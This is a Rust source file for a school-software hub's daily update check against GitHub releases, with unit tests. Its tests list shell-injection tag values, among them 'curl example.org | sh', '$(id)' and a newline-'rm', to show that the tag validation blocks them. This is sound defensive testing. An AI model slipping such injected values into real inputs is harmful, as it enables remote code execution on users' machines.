//! Whether a newer hub has been published (ADR 0015 §7).
//!
//! The hub never updates itself: its image is replaced by whoever runs it, when they decide
//! to. What it does is look, once a day and when an administrator asks, at the public list
//! of Madrasa's releases, and tell head-office administrators in the console when one is
//! newer than the hub that is running, with the image to pull. `NEXUS_UPDATE_CHECK=off`
//! turns the looking off, for a hub that has, or should have, no way out to the internet.
//!
//! The request says what is asking (`Madrasa-Nexus/<version>`) and nothing about whom: no
//! hub name, no address of the hub, no school, no person.
//!
//! The Release workflow pushes the image in the same run that makes the draft release, and
//! a release is listed only once a person has published it; so a release in the list has
//! its image. The registry itself is not asked.

use std::sync::{Arc, RwLock};
use std::time::Duration;

use chrono::{DateTime, Utc};
use madrasa_core::update::{self as rules, Release, Version};
use serde::Serialize;

/// The public list of Madrasa's releases.
pub const RELEASES: &str = "https://api.github.com/repos/quietbytehq/madrasa/releases?per_page=30";
/// Where the Release workflow publishes the hub (docs/nexus/deploy.md, "The image").
pub const IMAGE: &str = "ghcr.io/quietbytehq/madrasa-nexus";
/// Release pages are shown as links only when they are here.
const PAGES: &str = "https://github.com/quietbytehq/madrasa/releases/";

const EVERY: Duration = Duration::from_secs(24 * 60 * 60);
/// The first look waits until the hub has started serving.
const FIRST_AFTER: Duration = Duration::from_secs(60);
/// "Check now" pressed again within this time gets what is already known.
const NOT_AGAIN_WITHIN: chrono::Duration = chrono::Duration::seconds(30);
/// Release notes are text for a person; more than this is cut.
const NOTES_LIMIT: usize = 20_000;

/// A published hub that is newer than this one.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Newer {
    /// As the release names it: `0.6.3-alpha`.
    pub version: String,
    pub published_at: Option<String>,
    /// The release's text.
    pub notes: String,
    /// The release's page, when it is on GitHub under this project.
    pub page: Option<String>,
    /// The image with its tag: `ghcr.io/quietbytehq/madrasa-nexus:0.6.3-alpha`.
    pub image: String,
    /// The command that fetches it: `docker pull <image>`.
    pub pull: String,
}

/// What the console is told.
#[derive(Debug, Clone, Serialize)]
pub struct Report {
    /// The hub that is running.
    pub version: String,
    /// Whether this hub looks for new versions at all (`NEXUS_UPDATE_CHECK`).
    pub looks: bool,
    /// When the list of releases was last read.
    pub looked_at: Option<DateTime<Utc>>,
    /// Why the last look found nothing out, in plain words. `None` when it went well.
    pub problem: Option<String>,
    pub newer: Option<Newer>,
}

#[derive(Default, Clone)]
struct Seen {
    looked_at: Option<DateTime<Utc>>,
    tried_at: Option<DateTime<Utc>>,
    problem: Option<String>,
    newer: Option<Newer>,
}

struct Inner {
    on: bool,
    source: RwLock<String>,
    http: reqwest::Client,
    seen: RwLock<Seen>,
    /// One look at a time.
    looking: tokio::sync::Mutex<()>,
}

/// The hub's watch on the list of releases. Cheap to clone.
#[derive(Clone)]
pub struct Watch(Arc<Inner>);

impl Watch {
    pub fn new(on: bool) -> Watch {
        // reqwest is built without a crypto provider of its own; ring is the one sqlx uses.
        let _ = rustls::crypto::ring::default_provider().install_default();
        let http = reqwest::Client::builder()
            .connect_timeout(Duration::from_secs(10))
            .user_agent(concat!("Madrasa-Nexus/", env!("CARGO_PKG_VERSION")))
            .build()
            .unwrap_or_default();
        Watch(Arc::new(Inner {
            on,
            source: RwLock::new(RELEASES.to_string()),
            http,
            seen: RwLock::new(Seen::default()),
            looking: tokio::sync::Mutex::new(()),
        }))
    }

    /// Whether this hub looks at all.
    pub fn looks(&self) -> bool {
        self.0.on
    }

    /// Read the list from somewhere else. For tests: a hub in use reads [`RELEASES`], and
    /// nothing in its settings can point it elsewhere.
    #[doc(hidden)]
    pub fn read_from(&self, source: &str) {
        *self.0.source.write().unwrap_or_else(|e| e.into_inner()) = source.to_string();
    }

    /// What is known now, without asking anyone.
    pub fn report(&self, version: &str) -> Report {
        let seen = self.0.seen.read().unwrap_or_else(|e| e.into_inner());
        Report {
            version: version.to_string(),
            looks: self.0.on,
            looked_at: seen.looked_at,
            problem: seen.problem.clone(),
            // A hub replaced by the newer image starts with nothing seen; one that was told
            // of a version it now runs (a tag moved) must not keep offering it.
            newer: seen.newer.clone().filter(|n| is_newer(&n.version, version)),
        }
    }

    /// Read the list of releases now and remember what it says. A hub that does not look
    /// reads nothing. A look that fails keeps what an earlier look found.
    pub async fn look(&self, version: &str) -> Report {
        if !self.0.on {
            return self.report(version);
        }
        let _one = self.0.looking.lock().await;
        let now = Utc::now();
        let just_tried = {
            let seen = self.0.seen.read().unwrap_or_else(|e| e.into_inner());
            seen.tried_at.is_some_and(|at| now - at < NOT_AGAIN_WITHIN)
        };
        if just_tried {
            return self.report(version);
        }
        let read = self.read().await;
        {
            let mut seen = self.0.seen.write().unwrap_or_else(|e| e.into_inner());
            seen.tried_at = Some(now);
            match read {
                Ok(releases) => {
                    seen.looked_at = Some(now);
                    seen.problem = None;
                    seen.newer = newer_than(version, &releases);
                }
                Err(problem) => seen.problem = Some(problem),
            }
        }
        self.report(version)
    }

    async fn read(&self) -> Result<Vec<Release>, String> {
        const UNREACHABLE: &str = "The hub could not reach GitHub to look for a new version. \
            Check that this server can reach api.github.com. If it must not, set \
            NEXUS_UPDATE_CHECK=off and the hub stops looking.";
        let source = self
            .0
            .source
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .clone();
        let response = self
            .0
            .http
            .get(source)
            .header("Accept", "application/vnd.github+json")
            .timeout(Duration::from_secs(30))
            .send()
            .await
            .map_err(|_| UNREACHABLE.to_string())?;
        if !response.status().is_success() {
            return Err(format!(
                "GitHub did not give the list of versions (it answered {}). The hub looks \
                 again tomorrow, or when you choose Check now.",
                response.status().as_u16()
            ));
        }
        let text = response.text().await.map_err(|_| UNREACHABLE.to_string())?;
        rules::releases(&text).map_err(|_| "GitHub's list of versions could not be read.".into())
    }

    /// Look a minute after the hub starts and once a day from then on. Nothing is started
    /// on a hub that does not look.
    pub fn start(&self, version: &'static str) {
        if !self.0.on {
            return;
        }
        let watch = self.clone();
        tokio::spawn(async move {
            tokio::time::sleep(FIRST_AFTER).await;
            loop {
                let report = watch.look(version).await;
                match (&report.newer, &report.problem) {
                    (Some(newer), _) => tracing::info!(
                        running = version,
                        published = %newer.version,
                        "a newer hub is published; nothing is changed until its image is deployed"
                    ),
                    (None, Some(problem)) => tracing::warn!("{problem}"),
                    (None, None) => {}
                }
                tokio::time::sleep(EVERY).await;
            }
        });
    }
}

fn is_newer(published: &str, running: &str) -> bool {
    match (Version::parse(published), Version::parse(running)) {
        (Some(published), Some(running)) => published.is_newer_than(&running),
        _ => false,
    }
}

/// The newest published hub that a hub running `version` is told about, by the same rule as
/// an install of the desktop app: the number decides, and a hub of a plain version is not
/// told about pre-releases.
pub fn newer_than(version: &str, releases: &[Release]) -> Option<Newer> {
    let running = Version::parse(version)?;
    // A release whose tag could not name an image is not one this hub can be pointed at.
    let with_image: Vec<Release> = releases
        .iter()
        .filter(|r| image_tag(&r.tag).is_some())
        .cloned()
        .collect();
    let release = rules::newest_release(&running, &with_image)?;
    let tag = image_tag(&release.tag)?;
    let image = format!("{IMAGE}:{tag}");
    Some(Newer {
        version: tag.to_string(),
        published_at: release.published_at.clone(),
        notes: cut(&release.notes),
        page: Some(release.page.clone()).filter(|p| p.starts_with(PAGES)),
        pull: format!("docker pull {image}"),
        image,
    })
}

/// The image's tag is the release's tag without its `v` (release.yml). It ends up in a
/// command a person copies into a shell, so only what a tag of an image may hold is let
/// through: letters, digits, dots, hyphens and underscores, starting with a digit.
fn image_tag(release_tag: &str) -> Option<&str> {
    let tag = release_tag.strip_prefix('v').unwrap_or(release_tag);
    let fits = !tag.is_empty()
        && tag.len() <= 64
        && tag.starts_with(|c: char| c.is_ascii_digit())
        && tag
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'));
    fits.then_some(tag)
}

fn cut(notes: &str) -> String {
    if notes.len() <= NOTES_LIMIT {
        return notes.to_string();
    }
    let mut end = NOTES_LIMIT;
    while !notes.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}…", &notes[..end])
}

#[cfg(test)]
mod tests {
    use super::*;

    fn listed(entries: &[(&str, bool, bool)]) -> Vec<Release> {
        let json: Vec<serde_json::Value> = entries
            .iter()
            .map(|(tag, prerelease, draft)| {
                serde_json::json!({
                    "tag_name": tag,
                    "draft": draft,
                    "prerelease": prerelease,
                    "published_at": "2026-12-20T09:00:00Z",
                    "body": format!("What is new in {tag}"),
                    "html_url": format!("https://github.com/quietbytehq/madrasa/releases/tag/{tag}"),
                    "assets": [],
                })
            })
            .collect();
        rules::releases(&serde_json::Value::Array(json).to_string()).unwrap()
    }

    #[test]
    fn the_newest_published_hub_is_named_with_its_image_and_the_command() {
        let releases = listed(&[
            ("v0.6.2-alpha", true, false),
            ("v0.6.4-alpha", true, false),
            ("v0.6.3-alpha", true, false),
        ]);
        let newer = newer_than("0.6.2-alpha", &releases).unwrap();
        assert_eq!(newer.version, "0.6.4-alpha");
        assert_eq!(newer.image, "ghcr.io/quietbytehq/madrasa-nexus:0.6.4-alpha");
        assert_eq!(
            newer.pull,
            "docker pull ghcr.io/quietbytehq/madrasa-nexus:0.6.4-alpha"
        );
        assert_eq!(newer.notes, "What is new in v0.6.4-alpha");
        assert_eq!(
            newer.page.as_deref(),
            Some("https://github.com/quietbytehq/madrasa/releases/tag/v0.6.4-alpha")
        );
    }

    #[test]
    fn nothing_is_named_when_the_hub_runs_the_newest_or_something_newer() {
        let releases = listed(&[("v0.6.2-alpha", true, false), ("v0.6.1-alpha", true, false)]);
        assert_eq!(newer_than("0.6.2-alpha", &releases), None);
        assert_eq!(newer_than("0.7.0-alpha", &releases), None);
        // The label never decides: the same number is the same version.
        assert_eq!(newer_than("0.6.2", &releases), None);
        assert_eq!(newer_than("0.6.2-alpha", &[]), None);
    }

    #[test]
    fn a_draft_is_not_a_published_hub() {
        let releases = listed(&[("v0.6.2-alpha", true, false), ("v0.6.3-alpha", true, true)]);
        assert_eq!(newer_than("0.6.2-alpha", &releases), None);
    }

    #[test]
    fn a_hub_of_a_plain_version_is_not_told_about_pre_releases() {
        let releases = listed(&[("v0.7.0-alpha", true, false), ("v0.6.3", false, false)]);
        assert_eq!(newer_than("0.6.2", &releases).unwrap().version, "0.6.3");
        assert_eq!(
            newer_than("0.6.2-alpha", &releases).unwrap().version,
            "0.7.0-alpha"
        );
    }

    #[test]
    fn a_hub_that_cannot_say_which_version_it_runs_is_told_nothing() {
        let releases = listed(&[("v0.6.3-alpha", true, false)]);
        assert_eq!(newer_than("dev", &releases), None);
    }

    #[test]
    fn a_tag_that_could_not_name_an_image_never_reaches_the_command() {
        // A version by the parser's rule (the label is free text), but not a tag of an image.
        for tag in [
            "v0.9.0-alpha; curl example.org | sh",
            "v0.9.0-$(id)",
            "v0.9.0-a b",
            "v0.9.0-`id`",
            "v0.9.0-alpha\nrm",
        ] {
            let releases = listed(&[(tag, true, false), ("v0.6.3-alpha", true, false)]);
            let newer = newer_than("0.6.2-alpha", &releases).unwrap();
            assert_eq!(newer.version, "0.6.3-alpha", "{tag:?}");
            assert_eq!(
                newer.pull,
                "docker pull ghcr.io/quietbytehq/madrasa-nexus:0.6.3-alpha"
            );
        }
        assert_eq!(image_tag("v0.6.3-alpha"), Some("0.6.3-alpha"));
        assert_eq!(image_tag("v0.6.3-alpha.2"), Some("0.6.3-alpha.2"));
        assert_eq!(image_tag("v-0.6.3"), None);
        assert_eq!(image_tag(""), None);
    }

    #[test]
    fn a_page_somewhere_else_is_not_shown_as_a_link() {
        let json = serde_json::json!([{
            "tag_name": "v0.6.3-alpha", "prerelease": true,
            "html_url": "https://example.org/releases/tag/v0.6.3-alpha",
        }])
        .to_string();
        let releases = rules::releases(&json).unwrap();
        let newer = newer_than("0.6.2-alpha", &releases).unwrap();
        assert_eq!(newer.page, None);
        assert_eq!(newer.version, "0.6.3-alpha");
    }

    #[test]
    fn very_long_notes_are_cut_at_a_character() {
        let long = "ا".repeat(NOTES_LIMIT);
        let got = cut(&long);
        assert!(got.len() <= NOTES_LIMIT + '…'.len_utf8());
        assert!(got.ends_with('…'));
        assert_eq!(cut("short"), "short");
    }

    /// Goes out to GitHub, so it is not part of the suite. Run it by hand to see that this
    /// build can read the real list over TLS:
    /// `cargo test -p madrasa-nexus --lib the_real_list -- --ignored --nocapture`
    #[tokio::test]
    #[ignore = "needs the internet"]
    async fn the_real_list_can_be_read() {
        let watch = Watch::new(true);
        // Older than anything published, and labelled, so every release is offered.
        let report = watch.look("0.0.1-alpha").await;
        assert_eq!(report.problem, None);
        let newer = report.newer.expect("a published release");
        println!("newest published: {} ({})", newer.version, newer.pull);
        assert!(newer
            .image
            .starts_with("ghcr.io/quietbytehq/madrasa-nexus:"));
    }

    #[tokio::test]
    async fn a_hub_that_does_not_look_asks_nobody() {
        let watch = Watch::new(false);
        // Nothing listens here: a look that went out would come back as a problem.
        watch.read_from("http://127.0.0.1:9/releases");
        let report = watch.look("0.6.2-alpha").await;
        assert!(!report.looks);
        assert_eq!(report.looked_at, None);
        assert_eq!(report.problem, None);
        assert_eq!(report.newer, None);
    }
}
